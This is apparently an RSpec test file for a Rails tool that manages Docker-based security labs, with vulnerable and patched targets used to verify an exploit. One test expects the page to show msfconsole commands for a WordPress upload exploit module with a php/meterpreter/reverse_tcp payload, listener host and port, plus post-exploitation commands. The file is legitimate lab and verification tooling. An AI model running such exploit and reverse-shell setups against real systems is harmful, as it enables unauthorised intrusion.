require "rails_helper"
require "fileutils"

RSpec.describe "Labs" do
  let(:user) do
    User.create!(email_address: "developer@example.test", password: "password", password_confirmation: "password", role: :operator)
  end

  before do
    @root = Dir.mktmpdir("lab-request", Rails.root.join("tmp"))
    @directory = File.join(@root, "breeze")
    FileUtils.mkdir_p(@directory)
    File.write(File.join(@directory, "docker-compose.yml"), "services: {}\n")
    allow(Labs::PathPolicy).to receive(:root).and_return(File.realpath(@root))
    post session_path, params: { email_address: user.email_address, password: "password" }
  end

  after do
    FileUtils.remove_entry(@root) if @root && File.exist?(@root)
  end

  def lab_params
    {
      lab: {
        name: "Breeze verification",
        description: "Vulnerable and patched controls",
        working_directory: @directory,
        project_name: "breeze-verification",
        compose_files_text: "docker-compose.yml",
        services_text: ""
      }
    }
  end

  it "registers a persistent Compose lab" do
    expect {
      post labs_path, params: lab_params
    }.to change(Lab, :count).by(1)

    lab = Lab.last
    expect(response).to redirect_to(lab)
    expect(lab.working_directory).to eq(File.realpath(@directory))
  end

  it "adds a vulnerable lab target" do
    lab = Lab.create!(lab_params[:lab])

    expect {
      post lab_targets_path(lab), params: {
        lab_target: {
          name: "Breeze 2.4.4",
          host: "127.0.0.1",
          port: 8081,
          scheme: "http",
          purpose: "vulnerable",
          expected_version: "2.4.4",
          compose_service: "vuln",
          health_path: "/"
        }
      }
    }.to change(lab.lab_targets, :count).by(1)

    expect(response).to redirect_to(lab)
    expect(lab.lab_targets.last.compose_service).to eq("vuln")
  end

  it "uses model-compatible values for health protocol choices" do
    lab = Lab.create!(lab_params[:lab])

    get new_lab_target_path(lab)

    expect(response).to have_http_status(:ok)
    expect(response.body).to include('value="http"')
    expect(response.body).not_to include('value="HTTP"')
  end

  it "queues Prepare and clears stale preparation steps" do
    lab = Lab.create!(lab_params[:lab].merge(operation_steps: [ { "name" => "Old step", "state" => "failed" } ]))

    expect {
      post prepare_lab_path(lab)
    }.to have_enqueued_job(LabOperationJob).with(lab.id, kind_of(String), "prepare")

    expect(lab.reload.operation).to eq("prepare")
    expect(lab.operation_steps).to eq([])
    expect(response).to redirect_to(lab)
  end

  it "queues start as a background operation" do
    lab = Lab.create!(lab_params[:lab])

    expect {
      post start_lab_path(lab)
    }.to have_enqueued_job(LabOperationJob).with(lab.id, kind_of(String), "start")

    expect(lab.reload.operation_state).to eq("running")
    expect(response).to redirect_to(lab)
  end

  it "shows live services and target health" do
    lab = Lab.create!(lab_params[:lab])
    target = lab.lab_targets.create!(name: "Vulnerable", host: "127.0.0.1", port: 8081)
    compose = instance_double(Labs::Compose)
    allow(Labs::Compose).to receive(:new).with(lab).and_return(compose)
    allow(compose).to receive(:containers).and_return([
      Labs::Compose::Container.new(name: "breeze-vulnerable", service: "vulnerable", state: "running", health: "healthy", status: "Up")
    ])
    allow(Labs::TargetHealth).to receive(:call).with(target).and_return(Labs::TargetHealth::Result.new(state: "reachable", detail: "HTTP 200"))

    get lab_path(lab)

    expect(response).to have_http_status(:ok)
    expect(response.body).to include("breeze-vulnerable")
    expect(response.body).to include("HTTP 200")
  end

  it "shows preparation steps and automatic refresh while running" do
    lab = Lab.create!(lab_params[:lab].merge(
      operation: "prepare",
      operation_state: "running",
      operation_steps: [ { "name" => "Compose services", "state" => "running", "detail" => "Starting" } ]
    ))
    compose = instance_double(Labs::Compose, containers: [])
    allow(Labs::Compose).to receive(:new).with(lab).and_return(compose)

    get lab_path(lab)

    expect(response).to have_http_status(:ok)
    expect(response.body).to include('data-controller="operation-refresh"')
    expect(response.body).to include('id="lab-readiness"')
    expect(response.body).to include("PREPARING LAB")
    expect(response.body).to include("0/4 checks passed")
    expect(response.body).to include("Compose services")
    expect(response.body).to include("This page refreshes automatically")
  end

  it "shows Ready for verification only after a successful Prepare" do
    lab = Lab.create!(lab_params[:lab].merge(operation: "prepare", operation_state: "succeeded"))
    compose = instance_double(Labs::Compose, containers: [])
    allow(Labs::Compose).to receive(:new).with(lab).and_return(compose)

    get lab_path(lab)

    expect(response).to have_http_status(:ok)
    expect(response.body).to include('id="lab-readiness"')
    expect(response.body).to include("READY FOR VERIFICATION")
    expect(response.body).to include("All targets and callback checks passed")
  end

  it "shows a prominent preparation failure and the failed step" do
    lab = Lab.create!(lab_params[:lab].merge(
      operation: "prepare",
      operation_state: "failed",
      operation_steps: [
        { "name" => "Compose services", "state" => "succeeded", "detail" => "Started" },
        { "name" => "Listener ports", "state" => "failed", "detail" => "0.0.0.0:4447 is already in use" }
      ]
    ))
    compose = instance_double(Labs::Compose, containers: [])
    allow(Labs::Compose).to receive(:new).with(lab).and_return(compose)

    get lab_path(lab)

    expect(response).to have_http_status(:ok)
    expect(response.body).to include('id="lab-readiness"')
    expect(response.body).to include("PREPARATION FAILED")
    expect(response.body).to include("Listener ports")
    expect(response.body).to include("0.0.0.0:4447 is already in use")
    expect(response.body).to include("Try Prepare again")
  end

  it "shows ready-to-paste commands for vulnerable and patched targets" do
    lab = Lab.create!(lab_params[:lab].merge(
      verification_module: "exploit/unix/webapp/wp_breeze_gravatar_upload",
      verification_options_text: "PAYLOAD=php/meterpreter/reverse_tcp\nLHOST=169.254.1.2\nLPORT=4444"
    ))
    vulnerable = lab.lab_targets.create!(name: "Vulnerable", host: "127.0.0.1", port: 8081, purpose: "vulnerable")
    lab.lab_targets.create!(name: "Patched", host: "127.0.0.1", port: 8082, purpose: "patched")
    compose = instance_double(Labs::Compose, containers: [])
    allow(Labs::Compose).to receive(:new).with(lab).and_return(compose)
    allow(Labs::TargetHealth).to receive(:call).and_return(Labs::TargetHealth::Result.new(state: "reachable", detail: "HTTP 200"))

    get lab_path(lab)

    expect(response).to have_http_status(:ok)
    expect(response.body).to include("Quick msfconsole verification")
    expect(response.body).to include("use exploit/unix/webapp/wp_breeze_gravatar_upload")
    expect(response.body).to include("set RHOSTS 127.0.0.1")
    expect(response.body).to include("set RPORT #{vulnerable.port}")
    expect(response.body).to include("set PAYLOAD php/meterpreter/reverse_tcp")
    expect(response.body).to include("set RPORT 8082")
    expect(response.body).to include("getuid")
    expect(response.body).to include("sysinfo")
    expect(response.body).to include('data-controller="clipboard"')
  end

  it "requires explicit confirmation before replacing containers and volumes" do
    lab = Lab.create!(lab_params[:lab])

    expect {
      post reset_lab_path(lab)
    }.not_to have_enqueued_job(LabOperationJob)

    expect(response).to redirect_to(lab)
    expect(lab.reload.operation_state).to eq("idle")
  end

  it "queues a confirmed clean reset" do
    lab = Lab.create!(lab_params[:lab])

    expect {
      post reset_lab_path(lab), params: { reset_confirmation: "RESET" }
    }.to have_enqueued_job(LabOperationJob).with(lab.id, kind_of(String), "reset")

    expect(lab.reload.operation).to eq("reset")
    expect(lab.operation_state).to eq("running")
  end

  it "generates independent CSRF forms for clean reset and reset-stop" do
    lab = Lab.create!(lab_params[:lab])
    compose = instance_double(Labs::Compose, containers: [])
    allow(Labs::Compose).to receive(:new).with(lab).and_return(compose)

    original_forgery_protection = ActionController::Base.allow_forgery_protection
    ActionController::Base.allow_forgery_protection = true
    get lab_path(lab)

    document = Nokogiri::HTML(response.body)
    reset_form = document.at_css("form[action='/labs/#{lab.id}/reset']")
    stop_form = document.at_css("form[action='/labs/#{lab.id}/reset_stop']")
    expect(reset_form.at_css("input[name=authenticity_token]")["value"]).to be_present
    expect(stop_form.at_css("input[name=authenticity_token]")["value"]).to be_present
  ensure
    ActionController::Base.allow_forgery_protection = original_forgery_protection
  end

  it "queues a confirmed clean reset followed by stop" do
    lab = Lab.create!(lab_params[:lab])

    expect {
      post reset_stop_lab_path(lab), params: { reset_confirmation: "RESET" }
    }.to have_enqueued_job(LabOperationJob).with(lab.id, kind_of(String), "reset_stop")

    expect(lab.reload.operation).to eq("reset_stop")
    expect(lab.operation_state).to eq("running")
  end

  it "discovers and loads repository definitions without duplicates or container operations" do
    File.write(File.join(@directory, "lab.yml"), <<~YAML)
      name: Repository Breeze
      project_name: repository-breeze
      compose_files:
        - docker-compose.yml
      targets:
        - name: Vulnerable
          host: 127.0.0.1
          port: 8081
          purpose: vulnerable
          compose_service: vuln
    YAML

    get labs_path
    expect(response.body).to include("Labs from this repository")
    expect(response.body).to include("Repository Breeze")

    expect {
      post load_repository_labs_path
    }.to change(Lab, :count).by(1)

    lab = Lab.find_by!(project_name: "repository-breeze")
    expect(lab.operation_state).to eq("idle")
    expect(lab.lab_targets.first.compose_service).to eq("vuln")

    expect {
      post load_repository_labs_path
    }.not_to change(Lab, :count)
  end

  it "requires authentication" do
    delete session_path
    get labs_path

    expect(response).to redirect_to(new_session_path)
  end
end
